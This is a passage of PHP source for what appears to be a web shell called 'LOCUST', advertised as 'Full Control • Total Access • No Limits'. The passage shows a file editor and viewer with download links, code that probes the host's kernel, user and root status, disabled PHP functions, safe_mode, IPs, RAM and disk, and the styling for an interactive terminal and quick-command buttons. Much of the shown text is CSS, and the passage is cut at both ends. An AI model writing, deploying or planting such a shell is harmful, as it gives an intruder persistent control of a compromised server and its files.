    echo '<meta name="viewport" content="width=device-width, initial-scale=1">';
    echo '<script src="https://unpkg.com/lucide@1.94.0/dist/umd/lucide.min.js" integrity="sha384-79V7K2ABx1XIcmhJL1nqxIhJIS15boHtocvm5iUGC1xZ+f/rBP81SSy2YJm/k6OG" crossorigin="anonymous"></script>';
    echo '<link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=JetBrains+Mono:wght@400;500;600;700&family=Inter:wght@400;600&display=swap">';
    echo '<style>';
    echo '*{box-sizing:border-box;margin:0;padding:0;}';
    echo 'body{background:#0b0c10;color:#e2e8f0;font-family:\'Inter\',sans-serif;padding:16px;}';
    echo '.top-bar{display:flex;justify-content:space-between;align-items:center;margin-bottom:12px;flex-wrap:wrap;gap:8px;}';
    echo '.btn{display:inline-flex;align-items:center;gap:6px;padding:7px 16px;border-radius:6px;font-family:\'JetBrains Mono\',monospace;font-size:12px;font-weight:600;text-decoration:none;border:1px solid #232838;background:#181b26;color:#e2e8f0;cursor:pointer;transition:all 0.2s;}';
    echo '.btn-primary{background:linear-gradient(135deg,#ff2a5f,#b80033);border-color:#ff2a5f;color:#fff;}';
    echo '.btn:hover{filter:brightness(1.2);transform:translateY(-1px);}';
    echo '.editor-wrap{position:relative;height:75vh;margin-bottom:16px;background:#06070a;border-radius:8px;}';
    echo 'textarea,.editor-highlight{width:100%;height:100%;border:1px solid #232838;border-radius:8px;padding:14px;font-family:\'JetBrains Mono\',Consolas,monospace;font-size:13px;line-height:1.5;font-weight:400;letter-spacing:normal;tab-size:4;white-space:pre-wrap;overflow-wrap:break-word;}';
    echo 'textarea{position:relative;display:block;background:#06070a;color:#00f5d4;outline:none;resize:none;caret-color:#00f5d4;}';
    echo '.editor-highlight{position:absolute;inset:0;overflow:hidden;pointer-events:none;color:#00f5d4;}.is-highlighted textarea{background:transparent;color:transparent;}.is-highlighted textarea::selection{background:rgba(255,42,95,0.3);}';
    echo '.hljs-keyword,.hljs-selector-tag,.hljs-literal{color:#ff2a5f;}.hljs-string,.hljs-attr{color:#06d6a0;}.hljs-number,.hljs-symbol,.hljs-title{color:#ffb703;}.hljs-comment,.hljs-quote{color:#64748b;}.hljs-variable,.hljs-type,.hljs-built_in{color:#c084fc;}';
    echo 'textarea:focus{border-color:#ff2a5f;box-shadow:0 0 0 2px rgba(255,42,95,0.3);}';
    echo '.icon{width:15px;height:15px;vertical-align:middle;}';
    echo '</style></head><body>';
    echo '<div class="top-bar">';
    echo '<div><a href="?d=' . hh(rawurlencode($cwd)) . '" class="btn"><i data-lucide="arrow-left" class="icon"></i> Back</a> <span style="margin-left:10px;font-family:\'JetBrains Mono\',monospace;font-size:13px;color:#ffb703;">Editing: ' . hh($ef) . '</span></div>';
    echo '</div>';
    if ($msg !== '') { echo '<div role="status" style="margin-bottom:12px;color:' . ($msgIsError ? '#ff2a5f' : '#ffb703') . ';">' . hh($msg) . '</div>'; }
    echo '<form method="post" id="editorForm">' . csrf_field();
    echo '<input type="hidden" name="edit_path" value="' . hh($ef) . '"><input type="hidden" name="edit_revision" value="' . hh($editRevision) . '">';
    echo '<div class="editor-wrap" id="editorWrap"><pre id="editorHighlight" class="editor-highlight" aria-hidden="true"></pre><textarea name="edit_content" aria-label="File contents" spellcheck="false">' . "\n" . hh($content) . '</textarea></div>';
    echo '<button type="submit" id="saveEditor" class="btn btn-primary"' . ($canEdit ? '' : ' disabled') . '><i data-lucide="save" class="icon"></i> Save Changes</button> <span id="highlightStatus" role="status" style="font-size:11px;color:#64748b;margin-left:8px;">Ctrl+S / Cmd+S to save</span>';
    echo ' <a href="?d=' . hh(rawurlencode($cwd)) . '&amp;view=' . hh(rawurlencode($ef)) . '" target="_blank" rel="noopener" class="btn">Open current file</a>';
    echo '</form>';
    ?>
<script>
var editor = document.querySelector('textarea[name=edit_content]');
var initial = <?php echo json_encode($initialContent, JSON_HEX_TAG | JSON_HEX_AMP | JSON_HEX_APOS | JSON_HEX_QUOT | JSON_INVALID_UTF8_SUBSTITUTE); ?>;
initial = initial.replace(/\r\n?/g, '\n');
var language = <?php echo json_encode($language); ?>;
var saving = false;
var editorForm = document.getElementById('editorForm');
var highlight = document.getElementById('editorHighlight');
function renderHighlight() {
    var available = window.hljs && language && hljs.getLanguage(language) && editor.value.length <= 1048576;
    document.getElementById('editorWrap').classList.toggle('is-highlighted', !!available);
    if (available) { highlight.innerHTML = hljs.highlight(editor.value + '\n', {language:language, ignoreIllegals:true}).value; }
    else { highlight.textContent = ''; }
    highlight.style.width = editor.clientWidth + 2 + 'px';
    highlight.scrollTop = editor.scrollTop;
    highlight.scrollLeft = editor.scrollLeft;
    document.getElementById('highlightStatus').textContent = (available ? language + ' highlighting' : 'Plain text (highlighting unavailable for this file)') + ' · Ctrl+S / Cmd+S to save';
}
editor.addEventListener('input', renderHighlight);
editor.addEventListener('scroll', function() { highlight.scrollTop = editor.scrollTop; highlight.scrollLeft = editor.scrollLeft; });
window.addEventListener('resize', renderHighlight);
editorForm.addEventListener('submit', function(event) { if (saving) { event.preventDefault(); return; } saving = true; document.getElementById('saveEditor').disabled = true; });
window.addEventListener('keydown', function(event) { if ((event.ctrlKey || event.metaKey) && event.key.toLowerCase() === 's') { event.preventDefault(); if (!saving && !document.getElementById('saveEditor').disabled) editorForm.requestSubmit(); } });
window.addEventListener('beforeunload', function(event) { if (!saving && editor.value !== initial) { event.preventDefault(); event.returnValue = ''; } });
renderHighlight();
if (window.lucide) lucide.createIcons();
</script></body></html>
    <?php
    exit;
}

// view file (read-only)
if (isset($_GET['view'])) {
    $vf = $_GET['view'];
    $preview = preview_info($vf);
    $content = $preview ? '' : read_file_content($vf);
    if ($content === false) { $content = '[cannot read file]'; }
    echo '<!DOCTYPE html><html><head><title>View - ' . hh(basename($vf)) . '</title>';
    echo '<meta name="viewport" content="width=device-width, initial-scale=1">';
    echo '<script src="https://unpkg.com/lucide@1.94.0/dist/umd/lucide.min.js" integrity="sha384-79V7K2ABx1XIcmhJL1nqxIhJIS15boHtocvm5iUGC1xZ+f/rBP81SSy2YJm/k6OG" crossorigin="anonymous"></script>';
    echo '<link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=JetBrains+Mono:wght@400;500;600;700&family=Inter:wght@400;600&display=swap">';
    echo '<style>';
    echo '*{box-sizing:border-box;margin:0;padding:0;}';
    echo 'body{background:#0b0c10;color:#e2e8f0;font-family:\'Inter\',sans-serif;padding:16px;}';
    echo '.top-bar{display:flex;justify-content:space-between;align-items:center;margin-bottom:12px;flex-wrap:wrap;gap:8px;}';
    echo '.btn{display:inline-flex;align-items:center;gap:6px;padding:7px 16px;border-radius:6px;font-family:\'JetBrains Mono\',monospace;font-size:12px;font-weight:600;text-decoration:none;border:1px solid #232838;background:#181b26;color:#e2e8f0;cursor:pointer;transition:all 0.2s;}';
    echo '.btn-amber{color:#ffb703;border-color:rgba(255,183,3,0.4);}';
    echo '.btn:hover{filter:brightness(1.2);transform:translateY(-1px);}';
    echo 'pre{background:#06070a;border:1px solid #232838;border-radius:8px;padding:14px;color:#a7f3d0;font-family:\'JetBrains Mono\',Consolas,monospace;font-size:13px;line-height:1.5;overflow:auto;max-height:80vh;white-space:pre-wrap;}';
    echo '.icon{width:15px;height:15px;vertical-align:middle;}';
    echo '</style></head><body>';
    echo '<div class="top-bar">';
    echo '<div><a href="?d=' . hh(rawurlencode($cwd)) . '" class="btn"><i data-lucide="arrow-left" class="icon"></i> Back</a> <span style="margin-left:10px;font-family:\'JetBrains Mono\',monospace;font-size:13px;color:#00f5d4;">Viewing: ' . hh($vf) . '</span></div>';
    if (!$preview) { echo '<a href="?d=' . hh(rawurlencode($cwd)) . '&amp;edit=' . hh(rawurlencode($vf)) . '" class="btn btn-amber"><i data-lucide="edit-3" class="icon"></i> Edit this file</a>'; }
    echo '<a href="?dl=' . hh(rawurlencode($vf)) . '" class="btn"><i data-lucide="download" class="icon"></i> Download</a></div>';
    $previewUrl = '?preview=' . hh(rawurlencode($vf));
    if ($preview && $preview['type'] === 'image') {
        echo '<div style="background:#06070a;border:1px solid #232838;border-radius:8px;padding:14px;text-align:center;"><img src="' . $previewUrl . '" alt="' . hh(basename($vf)) . '" style="max-width:100%;max-height:80vh;object-fit:contain;"></div>';
    } elseif ($preview) {
        echo '<iframe src="' . $previewUrl . '" title="PDF preview" sandbox="allow-scripts" referrerpolicy="no-referrer" style="width:100%;height:80vh;background:#06070a;border:1px solid #232838;border-radius:8px;"></iframe><p style="font-size:12px;color:#64748b;margin-top:8px;">If your browser cannot display this PDF, use Download.</p>';
    } else { echo '<pre>' . hh($content) . '</pre>'; }
    echo '<script>if(window.lucide){lucide.createIcons();}</script></body></html>';
    exit;
}

// -------- INFO PROBING --------
$uname = panel_uname();

$realUser = '?';
$isRoot = false;
if (function_exists('posix_geteuid') && function_exists('posix_getpwuid')) {
    $euid = @posix_geteuid();
    $pw = @posix_getpwuid($euid);
    if (is_array($pw) && isset($pw['name'])) { 
        $realUser = $pw['name'] . ' (uid=' . $euid . ')'; 
    }
    if ($euid === 0) { $isRoot = true; }
} elseif (function_exists('get_current_user')) {
    $realUser = @get_current_user();
    if (strtolower($realUser) === 'root' || strtolower($realUser) === 'system') { $isRoot = true; }
}
$user = 'locust';
$host = 'locust';

$srv = get_val($_SERVER, 'SERVER_SOFTWARE', 'unknown');
$srvIp = probe_server_ip();
$cliIp = probe_client_ip();
$ramInfo = probe_ram_info();
$diskInfo = probe_disk_info($cwd);

// disabled funcs
$disabled = @ini_get('disable_functions');
if (!$disabled) { $disabled = 'none'; }

// safe mode
$safe = @ini_get('safe_mode') ? 'ON' : 'OFF';

// parent dir
$parent = dirname($cwd);
if ($parent === '' || $parent === '.') { $parent = $cwd; }

// dir listing
$items = array();
$dh = @opendir($cwd);
if ($dh) {
    while (($f = readdir($dh)) !== false) {
        $items[] = $f;
    }
    closedir($dh);
    sort($items);
}

// Separate dirs and files, handling .. for parent directory
$dirs = array(); $files = array();
$hasDotDot = false;
$i = 0; $n = count($items);
while ($i < $n) {
    $it = $items[$i];
    if ($it === '.') {
        // skip . (current directory)
    } elseif ($it === '..') {
        $hasDotDot = true;
    } else {
        $full = $cwd . '/' . $it;
        if (@is_dir($full)) { $dirs[] = $it; } else { $files[] = $it; }
    }
    $i++;
}

$sort = get_val($_GET, 'sort', 'name');
if (!in_array($sort, array('name', 'size', 'perm', 'mtime'), true)) { $sort = 'name'; }
$order = get_val($_GET, 'order', 'asc') === 'desc' ? 'desc' : 'asc';
$perPage = (int)get_val($_GET, 'per_page', 25);
if (!in_array($perPage, array(25, 50, 100), true)) { $perPage = 25; }
usort($dirs, 'compare_entries'); usort($files, 'compare_entries');
$entries = array_merge($dirs, $files);
$totalEntries = count($entries);
$totalPages = max(1, (int)ceil($totalEntries / $perPage));
$page = max(1, min($totalPages, (int)get_val($_GET, 'page', 1)));
$all = array_slice($entries, ($page - 1) * $perPage, $perPage);
if ($hasDotDot) { array_unshift($all, '..'); }

$isWinOS = (strtoupper(substr(PHP_OS, 0, 3)) === 'WIN' || DIRECTORY_SEPARATOR === '\\');
?>
<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title><?php echo hh($TITLE); ?></title>
<script src="https://unpkg.com/lucide@1.94.0/dist/umd/lucide.min.js" integrity="sha384-79V7K2ABx1XIcmhJL1nqxIhJIS15boHtocvm5iUGC1xZ+f/rBP81SSy2YJm/k6OG" crossorigin="anonymous"></script>
<link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=JetBrains+Mono:wght@400;500;600;700;800&family=Inter:wght@400;500;600;700&display=swap">
<style type="text/css">
:root {
  color-scheme: dark;
  --bg: #090a0f;
  --bg-card: #11141d;
  --bg-card-alt: #171b26;
  --border: #232838;
  --border-focus: #ff2a5f;
  --text: #e2e8f0;
  --text-muted: #808d9e;
  --red: #ff2a5f;
  --red-glow: rgba(255, 42, 95, 0.35);
  --yellow: #ffb703;
  --yellow-glow: rgba(255, 183, 3, 0.3);
  --cyan: #00f5d4;
  --cyan-glow: rgba(0, 245, 212, 0.3);
  --green: #06d6a0;
  --blue: #3a86ff;
  --purple: #9d4edd;
}

* { margin:0; padding:0; box-sizing:border-box; }
body {
  background: var(--bg);
  background-image: 
    radial-gradient(ellipse at 50% 0%, rgba(255,42,95,0.06) 0%, transparent 60%),
    radial-gradient(ellipse at 100% 100%, rgba(0,245,212,0.03) 0%, transparent 50%);
  color: var(--text);
  font-family: 'Inter', -apple-system, BlinkMacSystemFont, sans-serif;
  font-size: 13px;
  line-height: 1.5;
  padding: 16px;
  min-height: 100vh;
}

code, pre, kbd, samp, .mono {
  font-family: 'JetBrains Mono', Consolas, monospace;
}

a { color: var(--yellow); text-decoration: none; transition: all 0.2s ease; }
a:hover { color: #fff; text-shadow: 0 0 8px var(--yellow-glow); }

/* Buttons */
.btn {
  display: inline-flex;
  align-items: center;
  justify-content: center;
  gap: 6px;
  padding: 6px 14px;
  font-family: 'JetBrains Mono', monospace;
  font-size: 12px;
  font-weight: 600;
  border-radius: 6px;
  border: 1px solid var(--border);
  background: var(--bg-card-alt);
  color: var(--text);
  cursor: pointer;
  transition: all 0.2s cubic-bezier(0.4, 0, 0.2, 1);
  text-decoration: none;
  white-space: nowrap;
}
.btn:hover {
  border-color: var(--border-focus);
  background: rgba(255, 42, 95, 0.15);
  color: #fff;
  transform: translateY(-1px);
  box-shadow: 0 4px 12px var(--red-glow);
}
.btn:active { transform: translateY(0); }

.btn-primary {
  background: linear-gradient(135deg, #ff2a5f 0%, #b80033 100%);
  border-color: #ff2a5f;
  color: #fff;
  box-shadow: 0 2px 8px var(--red-glow);
}
.btn-primary:hover {
  background: linear-gradient(135deg, #ff4d79 0%, #d4003b 100%);
  box-shadow: 0 4px 16px rgba(255, 42, 95, 0.5);
  color: #fff;
}

.btn-amber {
  background: linear-gradient(135deg, rgba(255,183,3,0.15) 0%, rgba(255,183,3,0.05) 100%);
  border-color: rgba(255,183,3,0.4);
  color: var(--yellow);
}
.btn-amber:hover {
  background: var(--yellow);
  color: #000;
  border-color: var(--yellow);
  box-shadow: 0 4px 14px var(--yellow-glow);
}

.btn-cyan {
  background: linear-gradient(135deg, rgba(0,245,212,0.15) 0%, rgba(0,245,212,0.05) 100%);
  border-color: rgba(0,245,212,0.4);
  color: var(--cyan);
}
.btn-cyan:hover {
  background: var(--cyan);
  color: #000;
  border-color: var(--cyan);
  box-shadow: 0 4px 14px var(--cyan-glow);
}

.btn-sm {
  padding: 4px 9px;
  font-size: 11px;
  border-radius: 5px;
}

/* Action Badges in table */
.act-btn {
  display: inline-flex;
  align-items: center;
  gap: 3px;
  padding: 3px 7px;
  font-size: 11px;
  font-family: 'JetBrains Mono', monospace;
  font-weight: 500;
  border-radius: 4px;
  border: 1px solid var(--border);
  background: rgba(18, 20, 28, 0.8);
  color: var(--text-muted);
  text-decoration: none;
  transition: all 0.15s ease;
  margin: 1px;
}
.act-btn:hover { transform: translateY(-1px); }
.act-view:hover { color: var(--cyan); border-color: var(--cyan); background: rgba(0,245,212,0.12); }
.act-edit:hover { color: var(--green); border-color: var(--green); background: rgba(6,214,160,0.12); }
.act-dl:hover { color: var(--blue); border-color: var(--blue); background: rgba(58,134,255,0.12); }
.act-del:hover { color: var(--red); border-color: var(--red); background: rgba(255,42,95,0.15); }
.act-rn:hover { color: var(--yellow); border-color: var(--yellow); background: rgba(255,183,3,0.12); }
.act-chmod:hover { color: var(--purple); border-color: var(--purple); background: rgba(157,78,221,0.12); }
.act-copy:hover { color: #38bdf8; border-color: #38bdf8; background: rgba(56,189,248,0.12); }
.act-move:hover { color: #fb923c; border-color: #fb923c; background: rgba(251,146,60,0.12); }
.act-zip:hover { color: var(--yellow); border-color: var(--yellow); background: rgba(255,183,3,0.15); }

/* Inputs */
input:not([type]), input[type="text"], input[type="search"], input[type="password"], textarea, select {
  background: var(--bg-card-alt);
  color: var(--text);
  border: 1px solid rgba(255,255,255,0.18);
  padding: 6px 10px;
  font-family: 'JetBrains Mono', monospace;
  font-size: 12px;
  border-radius: 6px;
  outline: none;
  transition: all 0.2s ease;
}
input:not([type])::placeholder, input[type="text"]::placeholder, input[type="search"]::placeholder, textarea::placeholder { color: var(--text-muted); }
input:not([type]):focus, input[type="text"]:focus, input[type="search"]:focus, input[type="password"]:focus, textarea:focus, select:focus {
  border-color: var(--red);
  box-shadow: 0 0 0 2px var(--red-glow);
}

/* Custom file upload */
.file-upload-wrap {
  display: inline-flex;
  align-items: center;
  gap: 8px;
}
.file-upload-wrap input[type="file"] {
  display: none;
}
.file-upload-label {
  display: inline-flex;
  align-items: center;
  gap: 6px;
  padding: 4px 10px;
  background: var(--bg-card-alt);
  border: 1px dashed var(--border);
  border-radius: 5px;
  cursor: pointer;
  font-family: 'JetBrains Mono', monospace;
  font-size: 11px;
  color: var(--text-muted);
  transition: all 0.2s ease;
  position: relative;
}
.file-upload-label:hover {
  border-color: var(--cyan);
  color: var(--cyan);
}
.file-upload-label:focus-within {
  border-color: var(--red);
  color: var(--text);
  box-shadow: 0 0 0 2px var(--red-glow);
}
.file-upload-label input[type="file"] {
  position: absolute;
  width: 1px;
  height: 1px;
  margin: -1px;
  padding: 0;
  border: 0;
  overflow: hidden;
  clip: rect(0 0 0 0);
  clip-path: inset(50%);
  white-space: nowrap;
  opacity: 0;
}

/* Cards & Containers */
.card {
  background: var(--bg-card);
  border: 1px solid var(--border);
  border-radius: 8px;
  padding: 14px 16px;
  margin-bottom: 12px;
  box-shadow: 0 4px 20px rgba(0,0,0,0.3);
  position: relative;
}
.card-header {
  display: flex;
  align-items: center;
  justify-content: space-between;
  margin-bottom: 12px;
  padding-bottom: 8px;
  border-bottom: 1px solid rgba(255,255,255,0.06);
}
.card-title {
  display: flex;
  align-items: center;
  gap: 8px;
  font-weight: 700;
  font-size: 13px;
  letter-spacing: 0.5px;
  text-transform: uppercase;
  color: var(--yellow);
}

/* Centered Top Banner Header */
.top-header {
  display: flex;
  align-items: center;
  justify-content: space-between;
  padding: 12px 20px;
  background: linear-gradient(135deg, #161922 0%, #10121a 100%);
  border: 1px solid var(--border);
  border-radius: 8px;
  margin-bottom: 12px;
  box-shadow: 0 4px 24px rgba(0,0,0,0.4);
}
.header-side-left {
  flex: 1;
  display: flex;
  align-items: center;
  justify-content: flex-start;
}
.header-center {
  flex: 2;
  display: flex;
  justify-content: center;
  align-items: center;
  text-align: center;
}
.header-side-right {
  flex: 1;
  display: flex;
  align-items: center;
  justify-content: flex-end;
  gap: 8px;
}
.brand-logo {
  font-family: 'JetBrains Mono', monospace;
  font-size: 19px;
  font-weight: 800;
  letter-spacing: 1.5px;
  color: var(--red);
  text-shadow: 0 0 16px var(--red-glow);
  display: inline-flex;
  align-items: center;
  justify-content: center;
  gap: 10px;
}
.status-pill {
  display: inline-flex;
  align-items: center;
  gap: 5px;
  padding: 2px 8px;
  border-radius: 20px;
  font-size: 10px;
  font-weight: 700;
  background: rgba(6, 214, 160, 0.12);
  color: var(--green);
  border: 1px solid rgba(6, 214, 160, 0.3);
}
.status-dot {
  width: 6px;
  height: 6px;
  border-radius: 50%;
  background: var(--green);
  box-shadow: 0 0 6px var(--green);
  animation: pulse 2s infinite;
}

/* System Info Chips Grid */
.info-grid {
  display: grid;
  grid-template-columns: repeat(auto-fit, minmax(220px, 1fr));
  gap: 8px;
  margin-top: 10px;
}
.info-chip {
  display: flex;
  align-items: center;
  gap: 8px;
  padding: 7px 11px;
  background: rgba(11, 12, 16, 0.7);
  border: 1px solid var(--border);
  border-radius: 6px;
  font-size: 11px;
  font-family: 'JetBrains Mono', monospace;
  transition: all 0.15s ease;
}
.info-chip:hover {
  border-color: rgba(255, 42, 95, 0.35);
  background: rgba(18, 20, 28, 0.9);
}
.info-label {
  color: var(--text-muted);
  font-weight: 600;
}
.info-val {
  color: #fff;
  white-space: nowrap;
  overflow: hidden;
  text-overflow: ellipsis;
}

/* Breadcrumb Path Bar */
.path-bar {
  display: flex;
  align-items: center;
  gap: 8px;
  flex-wrap: wrap;
  padding: 8px 12px;
  background: var(--bg);
  border: 1px solid var(--border);
  border-radius: 6px;
  font-family: 'JetBrains Mono', monospace;
  font-size: 12px;
}
.path-bar .icon { color: var(--yellow); }
.path-segment {
  color: var(--cyan);
  padding: 2px 6px;
  border-radius: 4px;
  transition: all 0.15s ease;
}
.path-segment:hover {
  background: rgba(0, 245, 212, 0.1);
  color: #fff;
}
.path-sep { color: var(--text-muted); }

/* Table Styling */
.table-wrap {
  overflow-x: auto;
  border-radius: 8px;
  border: 1px solid var(--border);
  background: var(--bg-card);
  box-shadow: 0 4px 20px rgba(0,0,0,0.25);
  margin-bottom: 12px;
}
table {
  width: 100%;
  border-collapse: collapse;
  text-align: left;
}
th {
  background: #151822;
  color: var(--text-muted);
  font-family: 'JetBrains Mono', monospace;
  font-size: 11px;
  font-weight: 700;
  text-transform: uppercase;
  letter-spacing: 0.5px;
  padding: 10px 14px;
  border-bottom: 1px solid var(--border);
}
td {
  padding: 8px 14px;
  border-bottom: 1px solid rgba(35, 40, 56, 0.5);
  font-size: 12px;
  vertical-align: middle;
}
tr {
  transition: background 0.15s ease;
}
tr:hover {
  background: rgba(255, 42, 95, 0.04);
}
.cell-name {
  display: flex;
  align-items: center;
  gap: 8px;
  font-family: 'JetBrains Mono', monospace;
  font-weight: 500;
}
.file-badge {
  display: inline-flex;
  align-items: center;
  padding: 2px 6px;
  border-radius: 4px;
  font-family: 'JetBrains Mono', monospace;
  font-size: 10px;
  font-weight: 600;
}
.badge-perm {
  background: rgba(157, 78, 221, 0.12);
  color: var(--purple);
  border: 1px solid rgba(157, 78, 221, 0.25);
}
.badge-size {
  color: var(--text-muted);
  font-family: 'JetBrains Mono', monospace;
  font-size: 11px;
}
.badge-time {
  color: var(--text-muted);
  font-size: 11px;
  font-family: 'JetBrains Mono', monospace;
}

/* Icons */
.icon {
  width: 15px;
  height: 15px;
  display: inline-block;
  vertical-align: middle;
  flex-shrink: 0;
}
.icon-dir { color: var(--yellow); }
.icon-parent { color: var(--cyan); }
.icon-file { color: #94a3b8; }
.icon-php { color: #a855f7; }
.icon-code { color: #38bdf8; }
.icon-img { color: #f43f5e; }
.icon-zip { color: #eab308; }
.icon-txt { color: #64748b; }
.icon-exe { color: #22c55e; }

/* REAL INTERACTIVE TERMINAL EMULATOR */
.term-card {
  background: #06070a;
  border: 1px solid #1e2230;
  border-radius: 8px;
  box-shadow: 0 8px 30px rgba(0,0,0,0.6);
  overflow: hidden;
  margin-bottom: 12px;
}
.term-card.is-maximized { position:fixed; inset:16px; z-index:1000; display:flex; flex-direction:column; }
.term-card.is-maximized .term-body { flex:1; max-height:none; }
.btn:disabled { opacity:0.5; cursor:not-allowed; }
.term-topbar {
  display: flex;
  justify-content: space-between;
  align-items: center;
  background: #0f121a;
  padding: 8px 14px;
  border-bottom: 1px solid #1e2230;
}
.term-dots {
  display: flex;
  gap: 6px;
  align-items: center;
}
.term-dot {
  border: 0;
  padding: 0;
  cursor: pointer;
  width: 11px;
  height: 11px;
  border-radius: 50%;
  display: inline-block;
}
.dot-red { background: #ff5f56; box-shadow: 0 0 6px rgba(255,95,86,0.5); }
.dot-yellow { background: #ffbd2e; box-shadow: 0 0 6px rgba(255,189,46,0.5); }
.dot-green { background: #27c93f; box-shadow: 0 0 6px rgba(39,201,63,0.5); }
.term-title-text {
  font-family: 'JetBrains Mono', monospace;
  font-size: 11px;
  color: var(--text-muted);
  font-weight: 600;
  letter-spacing: 0.5px;
}
.term-body {
  padding: 14px;
  max-height: 480px;
  min-height: 240px;
  overflow-y: auto;
  font-family: 'JetBrains Mono', Consolas, monospace;
  font-size: 12px;
  line-height: 1.5;
  color: #e2e8f0;
  cursor: text;
}
.term-history-entry {
  margin-bottom: 10px;
}
.term-line-cmd {
  color: #00f5d4;
  font-weight: 600;
  display: flex;
  align-items: center;
  gap: 6px;
  flex-wrap: wrap;
}
.term-prompt-user {
  color: #ff2a5f;
  font-weight: 700;
}
.term-prompt-path {
  color: #ffb703;
}
.term-prompt-sym {
  color: #00f5d4;
  font-weight: 700;
}
.term-output-block {
  color: #a7f3d0;
  white-space: pre-wrap;
  margin-top: 4px;
  padding-left: 10px;
  border-left: 2px solid rgba(0, 245, 212, 0.2);
}
.term-active-line {
  display: flex;
  align-items: center;
  gap: 6px;
  margin-top: 8px;
}
.term-input {
  flex: 1;
  background: transparent !important;
  border: none !important;
  color: #fff !important;
  font-family: 'JetBrains Mono', monospace !important;
  font-size: 13px !important;
  padding: 0 !important;
  box-shadow: none !important;
  outline: none !important;
}

/* Quick Command Tags */
.quick-tags {
  display: flex;
  gap: 6px;
  flex-wrap: wrap;
  padding: 10px 14px;
  background: #0a0d14;
  border-top: 1px solid #171b26;
}
.q-tag {
  padding: 3px 8px;
  font-family: 'JetBrains Mono', monospace;
  font-size: 11px;
  background: rgba(255,255,255,0.03);
  border: 1px solid var(--border);
  border-radius: 4px;
  color: var(--text-muted);
  cursor: pointer;
  transition: all 0.15s ease;
}
.q-tag:hover {
  border-color: var(--yellow);
  color: var(--yellow);
  background: rgba(255, 183, 3, 0.08);
}

.msg-banner {
  background: rgba(255, 183, 3, 0.12);
  border: 1px solid rgba(255, 183, 3, 0.35);
  color: var(--yellow);
  padding: 8px 14px;
  border-radius: 6px;
  margin-bottom: 12px;
  font-family: 'JetBrains Mono', monospace;
  font-size: 12px;
  display: flex;
  align-items: center;
  gap: 8px;
  animation: fadeIn 0.3s ease;
}

@keyframes fadeIn {
  from { opacity: 0; transform: translateY(-6px); }
  to { opacity: 1; transform: translateY(0); }
}

@keyframes pulse {
  0%, 100% { opacity: 1; transform: scale(1); }
  50% { opacity: 0.4; transform: scale(0.85); }
}
</style>
</head>
<body>

<!-- Centered Top Header -->
<div class="top-header">
  <div class="header-side-left">
    <a href="?d=<?php echo hh(rawurlencode($parent)); ?>" class="btn btn-amber btn-sm"><i data-lucide="corner-left-up" class="icon"></i> Parent Dir</a>
  </div>
  
  <div class="header-center">
    <div class="brand-logo">
      <i data-lucide="shield-alert" class="icon" style="width:22px;height:22px;color:var(--red);"></i>
      LOCUST
      <span class="status-pill"><span class="status-dot"></span> ACTIVE</span>
    </div>
  </div>
  
  <div class="header-side-right">
    <button type="button" id="restoreTerminal" class="btn btn-cyan btn-sm" style="display:none;" onclick="restoreTerminal();"><i data-lucide="terminal" class="icon"></i> Terminal</button>
    <?php if ($PASS !== '') { ?>
      <form method="post" style="display:inline-flex;margin:0;"><?php echo csrf_field(); ?><button type="submit" name="logout" value="1" class="btn btn-primary btn-sm"><i data-lucide="log-out" class="icon"></i> Logout</button></form>
    <?php } else { ?>
      <a href="#terminal-section" class="btn btn-cyan btn-sm"><i data-lucide="terminal" class="icon"></i> Terminal</a>
    <?php } ?>
  </div>
</div>

<!-- Centered Brand Banner -->
<div class="card" style="text-align:center; padding:18px 14px 14px; margin-bottom:12px; background:radial-gradient(ellipse at 50% 50%, rgba(255,42,95,0.08) 0%, #10121a 75%); border:1px solid #232838; box-shadow:0 4px 20px rgba(0,0,0,0.35);">
  <div style="margin-top:10px;">
    <div style="font-family:'JetBrains Mono',monospace; font-size:16px; font-weight:800; color:#ff2a5f; letter-spacing:3px; text-shadow:0 0 12px rgba(255,42,95,0.5);">LOCUST</div>
    <div style="font-family:'JetBrains Mono',monospace; font-size:11px; color:#ffb703; letter-spacing:1.5px; margin-top:4px; font-weight:600;">Full Control &bull; Total Access &bull; No Limits</div>
  </div>
</div>

<!-- System Information Console Block -->
<div class="card" style="padding:14px 18px; margin-bottom:12px; font-family:'JetBrains Mono',Consolas,monospace; font-size:12px; line-height:1.8; background:#11141d; border:1px solid #232838; border-radius:8px; box-shadow:0 4px 20px rgba(0,0,0,0.35);">
  <div style="display:flex; flex-direction:column; gap:6px;">
    <!-- Line 1: Uname -->
    <div style="display:flex; align-items:baseline; gap:8px; flex-wrap:wrap;">
      <span style="color:#ff2a5f; font-weight:700;"><i data-lucide="cpu" class="icon" style="width:14px;height:14px;vertical-align:middle;color:#ff2a5f;margin-right:2px;"></i>uname:</span>
      <span style="color:#e2e8f0;"><?php echo hh($uname); ?></span>
    </div>

    <!-- Line 2: User, Server, IP -->
    <div style="display:flex; align-items:center; gap:20px; flex-wrap:wrap;">
      <div>
        <span style="color:#00f5d4; font-weight:700;"><i data-lucide="user" class="icon" style="width:14px;height:14px;vertical-align:middle;color:#00f5d4;margin-right:2px;"></i>user:</span>
        <span style="color:<?php echo $isRoot ? '#ef4444;font-weight:bold;' : '#e2e8f0;'; ?>"><?php echo hh($user); ?></span>
      </div>
      <div>
        <span style="color:#ffb703; font-weight:700;"><i data-lucide="server" class="icon" style="width:14px;height:14px;vertical-align:middle;color:#ffb703;margin-right:2px;"></i>server:</span>
        <span style="color:#e2e8f0;"><?php echo hh($srv); ?></span>
      </div>
      <div>
        <span style="color:#3a86ff; font-weight:700;"><i data-lucide="globe" class="icon" style="width:14px;height:14px;vertical-align:middle;color:#3a86ff;margin-right:2px;"></i>ip:</span>
        <span style="color:#e2e8f0;"><?php echo hh($srvIp); ?></span>
      </div>
    </div>

    <!-- Line 3: PHP, Safe Mode, Disabled, RAM, Storage -->
    <div style="display:flex; align-items:center; gap:20px; flex-wrap:wrap;">
      <div>
        <span style="color:#a855f7; font-weight:700;"><i data-lucide="code" class="icon" style="width:14px;height:14px;vertical-align:middle;color:#a855f7;margin-right:2px;"></i>php:</span>
        <span style="color:#e2e8f0;"><?php echo hh(PHP_VERSION); ?></span>
      </div>
      <div>
        <span style="color:#ffb703; font-weight:700;">safe_mode:</span>
        <span style="color:#e2e8f0;"><?php echo $safe; ?></span>
      </div>
      <div>
